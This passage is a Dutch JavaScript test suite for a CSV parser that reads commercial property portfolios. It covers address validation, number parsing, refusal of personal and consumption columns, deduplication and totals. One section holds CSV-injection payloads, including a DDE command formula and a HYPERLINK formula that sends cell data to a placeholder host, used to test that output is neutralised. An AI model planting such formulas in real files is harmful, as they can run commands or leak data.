/* ============================================================================
   PORTEFEUILLE-INTELLIGENCE — TESTS
   ----------------------------------------------------------------------------
   De interessante tests hier zijn de NEGATIEVE. Dat een parser een nette CSV
   leest, bewijst niets: het bestand van een klant is nooit net. Bewezen wordt
   dus vooral wat deze laag WEIGERT:

     - een rij zonder herkenbaar adres (met het regelnummer erbij)
     - een getal dat onleesbaar is en dus géén nul wordt
     - een som over een deel van de portefeuille
     - een veld dat in Excel een formule zou worden
     - een kolom met verbruiksgegevens of een persoonsnaam
     - een score over een pand waarover wij bijna niets weten

   De regelnummers in de tests op de testportefeuilles worden UIT HET BESTAND
   opgezocht en niet hard ingetypt: een test die breekt omdat er een regel
   commentaar bij komt, meet het verkeerde.
   ========================================================================== */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, mkdtempSync, rmSync, writeFileSync, createReadStream } from 'node:fs';
import { join, dirname } from 'node:path';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';
import {
  leesCsv, leesCsvRijen, verkenScheider, kolomkaart, kopsleutel,
  valideerRij, ontleedAdresregel, ontleedHuisnummer, getalNl, postcodeNl, adressleutel,
  dedupeer, aggregeer, prioriteer, scoreVan,
  veiligVoorCsv, schrijfCsv, verwerkPortefeuille, verwerkPortefeuilleAsync,
  PORTEFEUILLESTATUS, FOUTCODE, GEWICHTEN, DEKKINGSDREMPEL,
} from '../portefeuille.mjs';

const HIER = dirname(fileURLToPath(import.meta.url));
const COMMERCIEEL = join(HIER, 'data', 'portefeuille-commercieel.csv');
const GEMENGD = join(HIER, 'data', 'portefeuille-gemengd.csv');

/** Het fysieke regelnummer waarop deze tekst in het bestand staat. */
function regelVan(tekst, naald) {
  const regels = tekst.split(/\r\n|\n|\r/);
  const i = regels.findIndex((r) => r.includes(naald));
  assert.ok(i >= 0, `'${naald}' staat niet in het bestand`);
  return i + 1;
}

/** Een rij zoals leesCsv hem aflevert. */
function rij(velden, regelnummer = 7) {
  return { regelnummer, velden };
}

/* ======================================================================== */
describe('CSV-ontleder · de vallen in een bestand uit Excel', () => {
  test('BOM, CRLF en een komma binnen aanhalingstekens in een puntkomma-bestand', () => {
    const tekst = '\ufeffReferentie;Adres;Plaats\r\nC-1;"Ratio 16, Duiven";Duiven\r\n';
    const uit = leesCsv(tekst);
    assert.equal(uit.scheidingsteken, ';');
    /* De BOM hoort bij het BESTAND en niet bij de eerste kolomkop. Blijft hij
       staan, dan heet de kolom '\ufeffReferentie' en wordt hij niet herkend. */
    assert.deepEqual(uit.kolommen.map((k) => k.ruw), ['Referentie', 'Adres', 'Plaats']);
    assert.equal(uit.rijen.length, 1);
    assert.equal(uit.rijen[0].velden.straat, 'Ratio 16, Duiven');
    assert.equal(uit.rijen[0].regelnummer, 2);
  });

  test('een komma binnen aanhalingstekens kiest NIET het scheidingsteken', () => {
    /* Zou hij dat wel doen, dan is elke rij een kolom te lang en staat het
       huisnummer in de plaatskolom. */
    const tekst = 'Adres;Plaats\n"Edisonweg 15, Purmerend";Purmerend\n';
    assert.equal(verkenScheider(tekst).scheider, ';');
    assert.equal(leesCsv(tekst).scheidingsteken, ';');
  });

  test('een puntkomma binnen aanhalingstekens kiest NIET het scheidingsteken in een kommabestand', () => {
    const tekst = 'Adres,Type\nEdisonweg 15,"hal 2; unit B"\n';
    const uit = leesCsv(tekst);
    assert.equal(uit.scheidingsteken, ',');
    assert.equal(uit.rijen[0].velden.vastgoedtype, 'hal 2; unit B');
  });

  test('tab als scheidingsteken', () => {
    const uit = leesCsv('Adres\tPlaats\nRatio 16\tDuiven\n');
    assert.equal(uit.scheidingsteken, '\t');
    assert.equal(uit.rijen[0].velden.plaats, 'Duiven');
  });

  test('een dubbel aanhalingsteken is één letterlijk aanhalingsteken', () => {
    const uit = leesCsv('Adres;Type\nRatio 16;"zeg ""ja"" tegen zon"\n');
    assert.equal(uit.rijen[0].velden.vastgoedtype, 'zeg "ja" tegen zon');
  });

  test('een regelovergang BINNEN een veld houdt de rij heel en de regelnummers fysiek', () => {
    const tekst = 'Adres;Type\n"Ratio 16";"hal 2\r\nunit B"\nEdisonweg 15;Bedrijfspand\n';
    const uit = leesCsv(tekst);
    assert.equal(uit.rijen.length, 2);
    /* Genormaliseerd naar \n, zodat een Excel-export en een Unix-export
       dezelfde waarde opleveren. */
    assert.equal(uit.rijen[0].velden.vastgoedtype, 'hal 2\nunit B');
    assert.equal(uit.rijen[1].regelnummer, 4, 'de volgende rij staat fysiek op regel 4');
  });

  test('lege regels worden overgeslagen maar verschuiven de regelnummers niet', () => {
    const uit = leesCsv('Adres;Plaats\nRatio 16;Duiven\n\n   \nEdisonweg 15;Purmerend\n');
    assert.equal(uit.rijen.length, 2);
    assert.equal(uit.telling.leeg, 2);
    assert.equal(uit.rijen[1].regelnummer, 5);
  });

  test('commentaarregels horen niet bij de gegevens en schuiven de nummering niet op', () => {
    const uit = leesCsv('# synthetisch bestand; niet echt\n# tweede regel\nAdres;Plaats\nRatio 16;Duiven\n');
    assert.equal(uit.telling.commentaar, 2);
    assert.equal(uit.kolommen.length, 2);
    assert.equal(uit.rijen[0].regelnummer, 4);
  });

  test('een bestand van één regel zonder regelovergang levert een kopregel en geen rijen', () => {
    const uit = leesCsv('Adres;Plaats');
    assert.equal(uit.status, PORTEFEUILLESTATUS.LEEG);
    assert.match(uit.waarom, /geen enkele gegevensregel/);
  });
});

/* ======================================================================== */
describe('CSV-ontleder · wat hij NIET stil mag doorlaten', () => {
  test('een aanhalingsteken dat nooit sluit, wordt GEMELD met de regel waar het opent', () => {
    /* Zonder melding slokt dat ene teken de rest van het bestand op als één
       veld, en dan staat er in het rapport "1 pand" over een lijst van 40. */
    const uit = leesCsv('Adres;Plaats\nRatio 16;Duiven\n"Edisonweg 15;Purmerend\nHazenweg 61;Hengelo\n');
    const f = uit.fouten.find((x) => x.code === FOUTCODE.AANHALING_NIET_GESLOTEN);
    assert.ok(f, 'een niet gesloten aanhalingsteken werd stil geslikt');
    assert.equal(f.regel, 3);
    assert.equal(f.blokkerend, true);
  });

  test('tekst achter een sluitend aanhalingsteken verdwijnt niet, maar wordt gemeld', () => {
    const uit = leesCsv('Adres;Plaats\n"Ratio 16"rommel;Duiven\n');
    const f = uit.fouten.find((x) => x.code === FOUTCODE.AANHALING_RESIDU);
    assert.ok(f, 'residu achter een aanhalingsteken werd niet gemeld');
    assert.equal(f.regel, 2);
    assert.equal(uit.rijen[0].velden.straat, 'Ratio 16rommel');
  });

  test('een regel met minder velden dan de kopregel wordt gemeld, niet verschoven', () => {
    const uit = leesCsv('Adres;Postcode;Plaats\nRatio 16;Duiven\n');
    const f = uit.fouten.find((x) => x.code === FOUTCODE.VELDAANTAL);
    assert.ok(f);
    assert.equal(f.regel, 2);
    /* Op POSITIE gekoppeld: 'Duiven' staat in de postcodekolom en wordt dus
       geen plaats. Een parser die opschuift, verzint een adres. */
    assert.equal(uit.rijen[0].velden.postcode, 'Duiven');
    assert.equal(uit.rijen[0].velden.plaats, undefined);
  });

  test('een bestand zonder identificerende kolom wordt GEWEIGERD, niet half gelezen', () => {
    const uit = verwerkPortefeuille('Omzet;Marge\n1000;20\n');
    assert.equal(uit.status, PORTEFEUILLESTATUS.GEWEIGERD);
    assert.match(uit.waarom, /straat, een postcode of een BAG-pandidentificatie/);
    assert.deepEqual(uit.panden, []);
  });

  test('een bestand waarin GEEN rij een adres oplevert, is LEEG met de reden en de regelnummers', () => {
    const uit = verwerkPortefeuille('Straat;Plaats\nBurchtstraat;Nijmegen\nKetsheuvel;Renkum\n');
    assert.equal(uit.status, PORTEFEUILLESTATUS.LEEG);
    assert.match(uit.waarom, /geen van de 2 gegevensregels/);
    assert.deepEqual(uit.fouten.filter((f) => f.code === FOUTCODE.GEEN_ADRES).map((f) => f.regel), [2, 3]);
  });
});

/* ======================================================================== */
describe('kolommen · wat dit bestand niet binnenkomt', () => {
  test('een verbruikskolom wordt GEWEIGERD en haar waarde bestaat nergens in de uitkomst', () => {
    /* VERBODEN_AANVRAAGVELDEN in contracten.mjs verbiedt deze velden in een
       aanvraag. Half lezen is het ergste van twee: dan reist de EAN mee naar
       een laag die hem niet mag dragen. */
    const tekst = 'Adres;Postcode;EAN;Jaarverbruik kWh;Contractvermogen\n'
      + 'Utrechtseweg 310;6812AR;871687400000123456;142000;160\n';
    const uit = verwerkPortefeuille(tekst);
    const geweigerd = uit.bestand.geweigerde_kolommen.map((k) => k.ruw);
    assert.deepEqual(geweigerd, ['EAN', 'Jaarverbruik kWh', 'Contractvermogen']);
    const alles = JSON.stringify(uit);
    assert.ok(!alles.includes('871687400000123456'), 'de EAN staat in de uitvoer');
    assert.ok(!alles.includes('142000'), 'het jaarverbruik staat in de uitvoer');
    for (const k of uit.bestand.geweigerde_kolommen) assert.match(k.waarom, /VERBODEN_AANVRAAGVELDEN/);
  });

  test('een persoonskolom wordt geweigerd met een eigen reden', () => {
    const uit = kolomkaart(['Straat', 'Contactpersoon', 'E-mail', 'Telefoon']);
    assert.deepEqual(uit.geweigerd.map((k) => k.ruw), ['Contactpersoon', 'E-mail', 'Telefoon']);
    for (const k of uit.geweigerd) assert.match(k.waarom, /persoonsgegeven/);
  });

  test('een bekende kolom gaat VOOR een weigerstam', () => {
    /* `woonplaatsnaam` bevat `naam` en `gemail` bevat `mail`. Wie eerst weigert
       en dan herkent, gooit de plaatskolom weg en houdt een portefeuille zonder
       plaatsen over. */
    const uit = kolomkaart(['straatnaam', 'woonplaatsnaam', 'gemeentenaam']);
    assert.deepEqual(uit.kolommen.map((k) => k.sleutel), ['straat', 'plaats', 'gemeente']);
    assert.deepEqual(uit.geweigerd, []);
  });

  test('een onbekende kolom wordt niet meegenomen, en gemeld dat hij dat niet is', () => {
    const uit = kolomkaart(['Straat', 'Kleur kozijnen']);
    assert.deepEqual(uit.genegeerd.map((k) => k.ruw), ['Kleur kozijnen']);
  });

  test('dezelfde kolom twee keer: de eerste geldt en de tweede wordt gemeld', () => {
    const uit = kolomkaart(['Postcode', 'PC']);
    assert.equal(uit.kolommen.length, 1);
    assert.match(uit.genegeerd[0].waarom, /staat eerder in dit bestand/);
  });

  test('kopteksten zijn ongevoelig voor hoofdletters, accenten en leestekens', () => {
    assert.equal(kopsleutel('Dak (m²)'), 'dakm2');
    assert.equal(kolomkaart(['DAKOPPERVLAK M2'])
      .kolommen[0].sleutel, 'dakoppervlak_m2');
    assert.equal(kolomkaart(['Gemeénte']).kolommen[0].sleutel, 'gemeente');
  });
});

/* ======================================================================== */
describe('valideerRij · een rij zonder herkenbaar adres is een FOUT met regelnummer', () => {
  test('een straat zonder huisnummer wordt geweigerd, niet overgeslagen', () => {
    const u = valideerRij(rij({ straat: 'Burchtstraat', plaats: 'Nijmegen' }, 12));
    assert.equal(u.geldig, false);
    assert.equal(u.adres, null);
    const f = u.fouten.find((x) => x.code === FOUTCODE.GEEN_ADRES);
    assert.ok(f);
    assert.equal(f.regel, 12);
    assert.equal(f.blokkerend, true);
    assert.match(f.melding, /regel 12/);
    assert.match(f.melding, /zonder huisnummer/);
  });

  test('een lege rij, een rij met alleen een plaats en een rij met alleen een nummer: alle drie fout', () => {
    for (const velden of [{}, { plaats: 'Arnhem' }, { huisnummer: '310' }, { postcode: '6812AR' }]) {
      const u = valideerRij(rij(velden, 3));
      assert.equal(u.geldig, false, `${JSON.stringify(velden)} werd geaccepteerd`);
      assert.equal(u.fouten.find((x) => x.code === FOUTCODE.GEEN_ADRES).regel, 3);
    }
  });

  test('een huisnummer dat geen nummer is, levert een adresfout en geen huisnummer 0', () => {
    const u = valideerRij(rij({ straat: 'Hazenweg', huisnummer: 'n.v.t.', plaats: 'Hengelo' }, 9));
    assert.equal(u.geldig, false);
    assert.ok(u.fouten.some((x) => x.code === FOUTCODE.HUISNUMMER_ONGELDIG));
    assert.ok(u.fouten.some((x) => x.code === FOUTCODE.GEEN_ADRES && x.regel === 9));
  });

  test('postcode met huisnummer is genoeg; straat met huisnummer en plaats ook', () => {
    assert.equal(valideerRij(rij({ postcode: '6812 AR', huisnummer: '310' })).geldig, true);
    assert.equal(valideerRij(rij({ straat: 'Ratio', huisnummer: '16', plaats: 'Duiven' })).geldig, true);
    /* Straat met huisnummer zonder plaats is NIET genoeg: dezelfde straatnaam
       met hetzelfde nummer bestaat in tientallen gemeenten. */
    assert.equal(valideerRij(rij({ straat: 'Ratio', huisnummer: '16' })).geldig, false);
  });

  test('een rij met alleen een pandidentificatie is bruikbaar, maar wordt gemeld', () => {
    const u = valideerRij(rij({ bag_pand_id: 'NL.IMBAG.Pand.0000100000000001' }, 5));
    assert.equal(u.geldig, true);
    assert.equal(u.bag_pand_id, '0000100000000001');
    assert.equal(u.fouten.find((x) => x.code === FOUTCODE.ALLEEN_PANDID).regel, 5);
  });

  test('één kolom `Adres` wordt gesplitst, ook met de straatnaam die met een cijfer begint', () => {
    const een = valideerRij(rij({ straat: 'Utrechtseweg 310-B01', postcode: '6812AR', plaats: 'Arnhem' }));
    assert.equal(een.adres.straat, 'Utrechtseweg');
    assert.equal(een.adres.huisnummer, 310);
    assert.equal(een.adres.toevoeging, 'B01');

    const twee = valideerRij(rij({ straat: '1e Constantijn Huygensstraat 12', plaats: 'Amsterdam' }));
    assert.equal(twee.adres.straat, '1e Constantijn Huygensstraat');
    assert.equal(twee.adres.huisnummer, 12);
  });

  test('een adresregel met een cijfer IN de straatnaam gaat goed uiteen', () => {
    /* `Plein 1944` in Nijmegen bestaat echt. Zonder de regel "de cijfergroep
       moet een nieuw woord beginnen" zou `Utrechtseweg 310-B01` huisnummer 1
       krijgen (de 01 uit B01) en `Piersonstraat 75-77` huisnummer 77. */
    assert.deepEqual(ontleedAdresregel('Plein 1944 12'), {
      straat: 'Plein 1944', huisnummer: 12, toevoeging: null, reeks: null, postcode: null, plaats: null,
    });
    assert.equal(ontleedAdresregel('Utrechtseweg 310-B01').huisnummer, 310);
    assert.deepEqual(ontleedAdresregel('Piersonstraat 75-77').reeks, [75, 77]);
    /* Postcode en plaats uit dezelfde regel, want zo levert een klant hem aan. */
    assert.deepEqual(ontleedAdresregel('Utrechtseweg 310, 6812 AR Arnhem'), {
      straat: 'Utrechtseweg', huisnummer: 310, toevoeging: null, reeks: null, postcode: '6812AR', plaats: 'Arnhem',
    });
  });

  test('een huisnummerreeks wordt gemeld en NIET uitgeklapt', () => {
    /* Uitklappen zou panden verzinnen: 75, 76 en 77 bestaan misschien niet
       alle drie. Melden laat de keuze bij de aanvrager. */
    const u = valideerRij(rij({ straat: 'Piersonstraat', huisnummer: '75-77', plaats: 'Nijmegen' }, 8));
    assert.equal(u.geldig, true);
    assert.equal(u.adres.huisnummer, 75);
    const f = u.fouten.find((x) => x.code === FOUTCODE.NUMMERREEKS);
    assert.equal(f.regel, 8);
    assert.equal(f.blokkerend, false);
    assert.match(f.melding, /75 tot en met 77/);
  });

  test('`310-1` is een eenheid en geen reeks', () => {
    assert.deepEqual(ontleedHuisnummer('310-1'), { huisnummer: 310, toevoeging: '1', reeks: null, fout: null });
    assert.deepEqual(ontleedHuisnummer('75-77').reeks, [75, 77]);
  });

  test('een postcode die geen postcode is, wordt niet overgenomen en niet gegokt', () => {
    const u = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', plaats: 'Hengelo', postcode: '7556' }, 4));
    assert.equal(u.geldig, true, 'de rij blijft bruikbaar via straat, nummer en plaats');
    assert.equal(u.adres.postcode, null);
    assert.equal(u.fouten.find((x) => x.code === FOUTCODE.POSTCODE_ONGELDIG).regel, 4);
    assert.equal(postcodeNl('0812AR').waarde, null, 'een postcode onder 1000 bestaat hier niet');
  });
});

/* ======================================================================== */
describe('valideerRij · getallen worden nooit stil een nul', () => {
  test('1.200 is twaalfhonderd en niet 1,2', () => {
    assert.equal(getalNl('1.200').waarde, 1200);
    assert.equal(getalNl('1.234,5').waarde, 1234.5);
    assert.equal(getalNl('12,5').waarde, 12.5);
    assert.equal(getalNl('1 240 m2').waarde, 1240);
    assert.equal(getalNl('860').waarde, 860);
  });

  test('een onleesbaar getal wordt NULL en uitdrukkelijk geen 0', () => {
    for (const ruw of ['onbekend', 'n.v.t.', '-', 'ca. 1200']) {
      const u = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', dakoppervlak_m2: ruw }, 6));
      assert.equal(u.kenmerken.dakoppervlak_m2, null, `'${ruw}' werd een getal`);
      assert.notEqual(u.kenmerken.dakoppervlak_m2, 0, `'${ruw}' werd een nul`);
      assert.equal(u.fouten.find((x) => x.code === FOUTCODE.GETAL_ONLEESBAAR).regel, 6);
    }
  });

  test('een negatieve oppervlakte wordt geweigerd en een formule in een getalkolom klapt niet om', () => {
    /* `-5` mag nooit stil 5 worden: dat is wat er gebeurt als de formulewas
       ook over getalkolommen loopt. */
    const neg = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', dakoppervlak_m2: '-5' }, 4));
    assert.equal(neg.kenmerken.dakoppervlak_m2, null);
    assert.match(neg.fouten.find((x) => x.code === FOUTCODE.GETAL_ONLEESBAAR).melding, /niet negatief/);

    const formule = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', dakoppervlak_m2: '=1+1' }, 4));
    assert.equal(formule.kenmerken.dakoppervlak_m2, null);
    assert.ok(formule.fouten.some((x) => x.code === FOUTCODE.GETAL_ONLEESBAAR));
  });

  test('een bouwjaar dat geen jaar is, wordt geweigerd', () => {
    const u = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', bouwjaar: '19' }, 2));
    assert.equal(u.kenmerken.bouwjaar, null);
    assert.ok(u.fouten.some((x) => x.code === FOUTCODE.GETAL_ONLEESBAAR && x.veld === 'bouwjaar'));
  });

  test('een label dat geen label is, wordt niet overgenomen', () => {
    const u = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', energielabel: 'groen' }, 2));
    assert.equal(u.kenmerken.energielabel, null);
    assert.ok(u.fouten.some((x) => x.code === FOUTCODE.LABEL_ONLEESBAAR));
    assert.equal(valideerRij(rij({ postcode: '6812AR', huisnummer: '310', energielabel: 'a+' })).kenmerken.energielabel, 'A+');
  });

  test('een onbekend vastgoedtype wordt niet gegokt maar ruw bewaard en gemeld', () => {
    const u = valideerRij(rij({ postcode: '6812AR', huisnummer: '310', vastgoedtype: 'hal 2; unit B' }, 2));
    assert.equal(u.kenmerken.vastgoedtype, null);
    assert.equal(u.kenmerken.vastgoedtype_ruw, 'hal 2; unit B');
    assert.ok(u.fouten.some((x) => x.code === FOUTCODE.TYPE_ONBEKEND));
    assert.equal(valideerRij(rij({ postcode: '6812AR', huisnummer: '310', vastgoedtype: 'Kantoor' })).kenmerken.vastgoedtype, 'kantoorpand');
  });

  test('alles wat uit het bestand komt, draagt DOOR_GEBRUIKER_VERSTREKT', () => {
    const u = valideerRij(rij({ postcode: '6812AR', huisnummer: '310' }));
    assert.equal(u.herkomst, 'DOOR_GEBRUIKER_VERSTREKT');
  });
});

/* ======================================================================== */
describe('CSV-injectie · een formuleveld komt nergens ongewijzigd uit', () => {
  const PAYLOADS = [
    '=1+1',
    '+1+1',
    '-1+1',
    '@SUM(A1:A9)',
    '=cmd|\' /C calc\'!A0',
    '=HYPERLINK("http://voorbeeld.invalid?x="&A1,"klik")',
    '\t=1+1',
  ];

  test('schrijfCsv levert GEEN veld op dat met =, +, - of @ begint', () => {
    const uit = schrijfCsv(['referentie'], PAYLOADS.map((p) => [p]));
    const regels = uit.replace(/^\ufeff/, '').trim().split('\r\n').slice(1);
    assert.equal(regels.length, PAYLOADS.length);
    for (const r of regels) {
      const eerste = r.startsWith('"') ? r.slice(1) : r;
      assert.ok(!/^[=+\-@]/.test(eerste), `dit veld voert nog uit: ${r}`);
    }
  });

  test('de payload is na terugkomst uit het bestand geen formule meer', () => {
    /* Heen EN terug: dit is de toets die telt. Een neutralisatie die de
       ontleder zelf weer ongedaan maakt, is geen neutralisatie. */
    const uit = schrijfCsv(['referentie', 'adres'], [['=1+1', 'Ratio 16']]);
    const terug = leesCsv(uit);
    assert.equal(terug.rijen[0].velden.referentie, "'=1+1");
    assert.equal(terug.rijen[0].velden.straat, 'Ratio 16');
  });

  test('een stuurteken kan het gelijkteken niet verstoppen', () => {
    /* `\u0001=1+1` begint niet met '=' en zou zonder de stuurtekenwas door de
       controle glippen; Excel negeert dat teken en voert de formule uit. */
    assert.equal(veiligVoorCsv('\u0001=1+1'), "'=1+1");
    assert.equal(veiligVoorCsv('a\u0000b'), 'ab');
  });

  test('een GETAL houdt zijn minteken en wordt geen tekst', () => {
    /* Anders levert de uitvoer een kolom waarop de ontvanger niet kan rekenen.
       Het onderscheid gaat over het TYPE: tekst is verdacht, een getal niet. */
    assert.equal(veiligVoorCsv(-5), '-5');
    assert.equal(veiligVoorCsv(1234.5), '1234,5');
    assert.equal(veiligVoorCsv(1234.5, { scheidingsteken: ',' }), '1234.5');
    assert.equal(veiligVoorCsv('-5'), "'-5", 'tekst met een minteken blijft verdacht');
  });

  test('een scheidingsteken, een aanhalingsteken en een regelovergang in een waarde overleven heen en terug', () => {
    const waarden = ['hal 2; unit B', 'zeg "ja"', 'regel1\nregel2', ''];
    const terug = leesCsv(schrijfCsv(['a', 'b', 'c', 'd'], [waarden]));
    assert.deepEqual(terug.rijen[0].velden, {}, 'onbekende kolommen worden niet overgenomen');
    /* Dus nog een keer met kolommen die de kaart wél kent. */
    const tweede = leesCsv(schrijfCsv(['straat', 'vastgoedtype'], [['Ratio 16', 'hal 2; unit "B"']]));
    assert.equal(tweede.rijen[0].velden.straat, 'Ratio 16');
    assert.equal(tweede.rijen[0].velden.vastgoedtype, 'hal 2; unit "B"');
  });

  test('aan de INVOERkant wordt het teken uit een tekstveld gehaald en gemeld', () => {
    const u = valideerRij(rij({ straat: '=HYPERLINK("http://voorbeeld.invalid")', plaats: 'Arnhem' }, 10));
    const f = u.fouten.find((x) => x.code === FOUTCODE.FORMULETEKEN);
    assert.ok(f, 'het formuleteken werd niet gemeld');
    assert.equal(f.regel, 10);
    assert.ok(!/^[=+\-@]/.test(String(u.adres?.straat ?? '')));
  });
});

/* ======================================================================== */
describe('dedupeer · twee adressen in hetzelfde pand zijn EEN pand', () => {
  const basis = { postcode: '6812AR', plaats: 'Arnhem', dakoppervlak_m2: '1240', vloeroppervlak_m2: '3400', bouwjaar: '1968' };

  test('hetzelfde adres anders geschreven is één pand, en de samenvoeging wordt gemeld', () => {
    const a = valideerRij(rij({ ...basis, straat: 'Utrechtseweg 310-B01' }, 2));
    const b = valideerRij(rij({ ...basis, straat: 'utrechtseweg  310 B01' }, 3));
    const uit = dedupeer([a, b]);
    assert.equal(uit.panden.length, 1);
    assert.deepEqual(uit.panden[0].regels, [2, 3]);
    assert.equal(uit.dubbelen.length, 1);
    assert.equal(uit.dubbelen[0].soort, 'ADRES');
    assert.equal(uit.dubbelen[0].behouden_regel, 2);
    assert.equal(uit.dubbelen[0].samengevoegde_regel, 3);
    /* Dezelfde eenheid twee keer: niets optellen. */
    assert.equal(uit.panden[0].kenmerken.vloeroppervlak_m2, 3400);
    assert.equal(uit.panden[0].kenmerken.dakoppervlak_m2, 1240);
  });

  test('twee verschillende adressen met dezelfde pandidentificatie: één pand, dak NIET opgeteld', () => {
    /* Dit is de duurste fout van de hele laag. Twee huurders noemen elk HET
       DAK van 860 m²; opgeteld is dat 1.720 m² dak dat niet bestaat, en
       daarmee een dakpotentieel dat de klant niet kan waarmaken. */
    const a = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', plaats: 'Hengelo', bag_pand_id: '0000100000000004', dakoppervlak_m2: '860', vloeroppervlak_m2: '2100' }, 4));
    const b = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', toevoeging: 'A', plaats: 'Hengelo', bag_pand_id: 'NL.IMBAG.Pand.0000100000000004', dakoppervlak_m2: '860', vloeroppervlak_m2: '640' }, 5));
    const uit = dedupeer([a, b]);
    assert.equal(uit.panden.length, 1);
    assert.equal(uit.panden[0].kenmerken.dakoppervlak_m2, 860, 'het dak werd opgeteld');
    /* Vloeroppervlak IS per eenheid en wordt dus wel opgeteld. */
    assert.equal(uit.panden[0].kenmerken.vloeroppervlak_m2, 2740);
    assert.equal(uit.panden[0].adressen.length, 2);
    assert.equal(uit.dubbelen[0].soort, 'BAG_PAND');
    assert.match(uit.dubbelen[0].waarom, /twee adressen in hetzelfde pand/);
  });

  test('het dak van het hoogste van twee opgaven wint, en een leeg veld maakt het niet leeg', () => {
    const a = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', plaats: 'Hengelo', bag_pand_id: '0000100000000004' }, 4));
    const b = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', toevoeging: 'A', plaats: 'Hengelo', bag_pand_id: '0000100000000004', dakoppervlak_m2: '860' }, 5));
    assert.equal(dedupeer([a, b]).panden[0].kenmerken.dakoppervlak_m2, 860);
    assert.equal(dedupeer([b, a]).panden[0].kenmerken.dakoppervlak_m2, 860);
  });

  test('dezelfde straat met hetzelfde nummer in een ANDERE plaats blijft twee panden', () => {
    /* De omgekeerde fout: te gretig samenvoegen. `Dorpsstraat 1` bestaat in
       tientallen gemeenten. */
    const a = valideerRij(rij({ straat: 'Dorpsstraat', huisnummer: '1', plaats: 'Renkum' }, 2));
    const b = valideerRij(rij({ straat: 'Dorpsstraat', huisnummer: '1', plaats: 'Velp' }, 3));
    assert.equal(dedupeer([a, b]).panden.length, 2);
  });

  test('een toevoeging onderscheidt twee eenheden zolang er geen pandidentificatie is', () => {
    const a = valideerRij(rij({ straat: 'Utrechtseweg', huisnummer: '310', plaats: 'Arnhem' }, 2));
    const b = valideerRij(rij({ straat: 'Utrechtseweg', huisnummer: '310', toevoeging: 'B01', plaats: 'Arnhem' }, 3));
    const uit = dedupeer([a, b]);
    assert.equal(uit.panden.length, 2, 'zonder pandidentificatie weten wij niet dat dit één pand is');
    assert.deepEqual(uit.dubbelen, []);
  });

  test('twee bouwjaren voor hetzelfde pand: het eerste geldt en het verschil wordt gemeld', () => {
    const a = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', plaats: 'Hengelo', bag_pand_id: '0000100000000004', bouwjaar: '1974' }, 4));
    const b = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', toevoeging: 'A', plaats: 'Hengelo', bag_pand_id: '0000100000000004', bouwjaar: '1988' }, 5));
    const p = dedupeer([a, b]).panden[0];
    assert.equal(p.kenmerken.bouwjaar, 1974);
    assert.match(p.samenvoegingen[0].waarom, /bouwjaar 1988/);
  });

  test('één pand met twee verschillende labels heeft geen label', () => {
    const a = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', plaats: 'Hengelo', bag_pand_id: '0000100000000004', energielabel: 'F' }, 4));
    const b = valideerRij(rij({ straat: 'Hazenweg', huisnummer: '61', toevoeging: 'A', plaats: 'Hengelo', bag_pand_id: '0000100000000004', energielabel: 'C' }, 5));
    const p = dedupeer([a, b]).panden[0];
    assert.equal(p.kenmerken.energielabel, null);
    assert.deepEqual(p.kenmerken.energielabels, ['F', 'C']);
  });

  test('een afgewezen rij komt de ontdubbeling niet in', () => {
    const goed = valideerRij(rij({ straat: 'Ratio', huisnummer: '16', plaats: 'Duiven' }, 2));
    const fout = valideerRij(rij({ straat: 'Burchtstraat', plaats: 'Nijmegen' }, 3));
    assert.equal(dedupeer([goed, fout]).panden.length, 1);
  });

  test('een dubbel pand telt ÉÉN keer mee in het totaal', () => {
    const a = valideerRij(rij({ ...basis, straat: 'Utrechtseweg 310-B01' }, 2));
    const b = valideerRij(rij({ ...basis, straat: 'utrechtseweg 310 B01' }, 3));
    const uit = dedupeer([a, b]);
    const samen = aggregeer(uit.panden);
    assert.equal(samen.panden, 1);
    assert.equal(samen.totalen.dakoppervlak_m2.som, 1240);
    assert.equal(samen.totalen.dakoppervlak_m2.van, 1);
  });

  test('de sleutel van een adres is onafhankelijk van accenten, strepen en hoofdletters', () => {
    assert.equal(
      adressleutel({ straat: 'Bart Crumstraat', huisnummer: 20, plaats: 'Heelsum' }),
      adressleutel({ straat: 'bart  crumstraat', huisnummer: 20, plaats: 'HEELSUM' })
    );
    assert.notEqual(
      adressleutel({ straat: 'Hazenweg', huisnummer: 61, plaats: 'Hengelo' }),
      adressleutel({ straat: 'Hazenweg', huisnummer: 61, toevoeging: 'A', plaats: 'Hengelo' })
    );
  });
});

/* ======================================================================== */
describe('aggregeer · elk totaal draagt zijn noemer', () => {
  function panden(n, metDak) {
    return Array.from({ length: n }, (_, i) => ({
      adres: { straat: 'Teststraat', huisnummer: i + 1, plaats: 'Arnhem' },
      adressen: [{ straat: 'Teststraat', huisnummer: i + 1, plaats: 'Arnhem' }],
      kenmerken: { dakoppervlak_m2: i < metDak ? 1000 : null, vloeroppervlak_m2: 2000, bouwjaar: 1980, energielabel: 'D', vastgoedtype: 'bedrijfspand' },
    }));
  }

  test('een som over 3 van de 50 panden wordt NIET gegeven, met de noemer in de reden', () => {
    const uit = aggregeer(panden(50, 3));
    const dak = uit.totalen.dakoppervlak_m2;
    assert.equal(dak.toonbaar, false);
    assert.equal(dak.n, 3);
    assert.equal(dak.van, 50);
    assert.equal(dak.dekking_pct, 6);
    assert.match(dak.waarom, /3 van de 50/);
    /* En er is geen getal om per ongeluk af te drukken. */
    assert.ok(!('som' in dak), 'er staat een som in een niet-toonbaar totaal');
    assert.ok(!('gemiddelde' in dak));
  });

  test('bij volledige dekking is het totaal toonbaar met n, van en dekking', () => {
    const dak = aggregeer(panden(50, 50)).totalen.dakoppervlak_m2;
    assert.equal(dak.toonbaar, true);
    assert.equal(dak.som, 50000);
    assert.equal(dak.n, 50);
    assert.equal(dak.van, 50);
    assert.equal(dak.dekking_pct, 100);
